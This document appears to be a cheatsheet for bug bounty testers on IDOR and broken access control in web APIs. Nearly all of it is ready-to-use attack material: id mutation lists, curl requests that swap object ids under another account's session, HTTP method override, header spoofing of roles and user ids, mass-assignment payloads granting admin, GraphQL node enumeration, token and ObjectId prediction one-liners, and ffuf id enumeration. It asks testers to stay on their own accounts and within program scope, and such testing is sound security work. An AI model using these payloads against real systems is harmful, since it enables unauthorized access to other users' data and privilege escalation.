# Payloads & Cheatsheet

Copy-paste request patterns, id mutations, and decoders. Replace `‹…›` with real values;
keep **account A's** session header on every request and swap only to **account B's**
object reference. `print`/read-only first; mutate only your own B objects.

---

## ID mutation quick-list (drop into any id field)

```
1025            baseline (your own)
1024  1026      adjacent ±1
0   -1   null   edge / fixture
2147483648      int overflow
00001025        zero-padded
1025.0          float
0x401           hex
1.025e3  +1025  sci / signed
1024,1025       delimited multi
[1025]          array wrap
[1024,1025]     array multi
{"id":1025}     object wrap
"1025"          int→string
true  false     boolean
*  %  _  .      wildcard
me→1025  self→1025  current→1025   static keyword → explicit
```

## The core two-account swap (curl)

```bash
A='Cookie: session=‹A-session›'        # attacker session (unchanged)
# baseline: A reads A's own object
curl -s -H "$A" 'https://‹t›/api/account?id=1024'
# the test: A reads B's object
curl -s -H "$A" 'https://‹t›/api/account?id=1025'
#   200 + B's data  → IDOR.   403/404/own-data → enforced.
```

## Verb / method tampering

```bash
for m in GET POST PUT PATCH DELETE HEAD OPTIONS; do
  printf '%s -> ' "$m"
  curl -s -o /dev/null -w '%{http_code}\n' -X "$m" -H "$A" "https://‹t›/api/user/1025"
done
# method override when the edge blocks the real verb:
curl -s -H "$A" -X POST -H 'X-HTTP-Method-Override: DELETE' "https://‹t›/api/user/1025"
```

## Parameter pollution / placement

```http
GET /api/account?id=1024&id=1025 HTTP/1.1          ; HPP (first vs last vs concat)
```
```bash
# id duplicated across path + body (desync guard vs handler)
curl -s -H "$A" -H 'Content-Type: application/json' \
  -X POST 'https://‹t›/api/order/1024' --data '{"orderId":1025}'
# add an unexpected explicit id to a session-inferred endpoint
curl -s -H "$A" 'https://‹t›/api/profile?user_id=1025'
```

## JSON wrapping / type juggling

```json
{"id": 1025}
{"id": [1025]}
{"id": [1024, 1025]}
{"id": {"id": 1025}}
{"id": "1025"}
{"id": 1025.0}
{"id": "00001025"}
{"id": -1}
{"id": "1024,1025"}
{"id": true}
```

## Content-type switch (same id, different parser)

```bash
curl -H "$A" -H 'Content-Type: application/json'                  --data '{"id":1025}'        https://‹t›/api/doc
curl -H "$A" -H 'Content-Type: application/x-www-form-urlencoded' --data 'id=1025'            https://‹t›/api/doc
curl -H "$A" -H 'Content-Type: application/xml'                   --data '<r><id>1025</id></r>' https://‹t›/api/doc
```

## API version downgrade / parallel routes

```
POST /api/v2/orders/1025   →   /api/v1/…   /api/beta/…   /internal/…   /legacy/…   /mobile/…
```

## Path-normalization / trailing variants

```
/api/user/1025        /api/user/1025/       /api/user/1025.json    /api/user/1025%00
/API/USER/1025        //api//user/1025      /api/./user/1025       /api/user/1025;x=y
```

## Front-end authz header override

```http
GET / HTTP/1.1
X-Original-URL: /api/admin/users/1025
```
```http
GET / HTTP/1.1
X-Rewrite-URL: /api/admin/users/1025
```

## Identity / role / tenant header spoofing

```
X-User-Id: 1025         X-Account-Id: 1025     X-Customer-Id: 1025
X-Tenant-Id: orgB       X-Org-Id: 2
X-Role: admin           X-Is-Admin: true       X-Roles: admin
X-Forwarded-User: admin X-Remote-User: admin   X-Auth-Request-User: admin
Referer: https://‹t›/admin
```

## Mass-assignment (BOPLA) field injection

```json
{"role":"admin"}        {"isAdmin":true}       {"is_superuser":true}
{"ownerId":‹you›}       {"userId":1025}        {"tenantId":"orgB"}
{"status":"paid"}       {"balance":0}          {"discount":100}
{"verified":true}       {"emailVerified":true} {"approved":true}
{"user":{"roles":[{"name":"admin"}]}}          (nested)
{"id":1025,"email":"‹you›@test"}               (write IDOR via update)
```

## GraphQL node / batching

```graphql
# decode/edit/re-encode a global id: base64("User:1024") -> change int or Type
query {
  a: node(id:"VXNlcjoxMDI1"){ ...on User { id email } }
  b: node(id:"VXNlcjoxMDI2"){ ...on User { id email } }
}
```
```bash
# schema / id-returning fields
curl -s -H "$A" -H 'Content-Type: application/json' https://‹t›/graphql \
  --data '{"query":"{__schema{types{name fields{name}}}}"}'
```

---

## Decoders & id generators (one-liners)

```bash
# base64 / base64url
echo 'dXNlcjoxMDI0' | base64 -d                 # -> user:1024
echo -n 'user:1025' | base64                     # re-encode

# hex / url
python3 -c "print(bytes.fromhex('37353331').decode())"     # hex -> 7531
python3 -c "import urllib.parse as u;print(u.unquote('%37%35%33%31'))"

# hash a guessable pre-image (token == md5/sha1/sha256 of known value)
printf '%s' 'victim@mail.com' | md5sum
printf '%s' 'victim@mail.com' | sha1sum
printf '%s' 'victim@mail.com' | sha256sum

# hashids / sqids (install the lib matching the app)
python3 -c "from hashids import Hashids;h=Hashids(salt='‹salt›');print(h.decode('86Rf07'));print(h.encode(1025))"
python3 -c "from sqids import Sqids;s=Sqids();print(s.decode('86Rf07'));print(s.encode([1025]))"

# MongoDB ObjectId: read timestamp, hold machine/pid, bump counter
python3 -c "import bson,struct;o=bson.ObjectId('5ae9b90a2c144b9def01ec37');print(int(o.generation_time.timestamp()))"
python3 -c "base='5ae9b90a2c144b9def01';print([base+format(c,'06x') for c in range(0,5)])"

# UUIDv1: extract embedded timestamp + node (check version first: 3rd group starts with 1)
python3 -c "import uuid;u=uuid.UUID('95f6e264-bb00-11ec-8833-00155d01ef00');print('ver',u.version,'node',hex(u.node),'time',(u.time-0x01b21dd213814000)/1e7)"

# JWT: decode header+payload (no verify) to see sub/role/tenant
python3 -c "import base64,sys;p=sys.argv[1].split('.');import json;[print(json.loads(base64.urlsafe_b64decode(s+'=='*(-len(s)%4)))) for s in p[:2]]" '‹jwt›'
```

## Enumeration list builders (your own range only)

```bash
seq 1000 2000                                   > ids.txt
seq -w 00001000 00002000                        > ids_padded.txt
for i in $(seq 1024 1124); do printf '0x%x\n' "$i"; done > ids_hex.txt
```
```bash
# ffuf a path id with A's session; auto-calibrate to drop decoys
ffuf -u 'https://‹t›/api/orders/FUZZ' -w ids.txt -H "$A" -mc 200 -ac
# qsreplace an existing URL list onto a swapped id
cat urls.txt | qsreplace 1025
```

> Grep match / 200 ≠ confirmed IDOR. Verify the body carries **B's** distinguishing data
> (or B's object actually changed), on your own two accounts, before reporting. Respect
> program rate limits and out-of-scope lists.
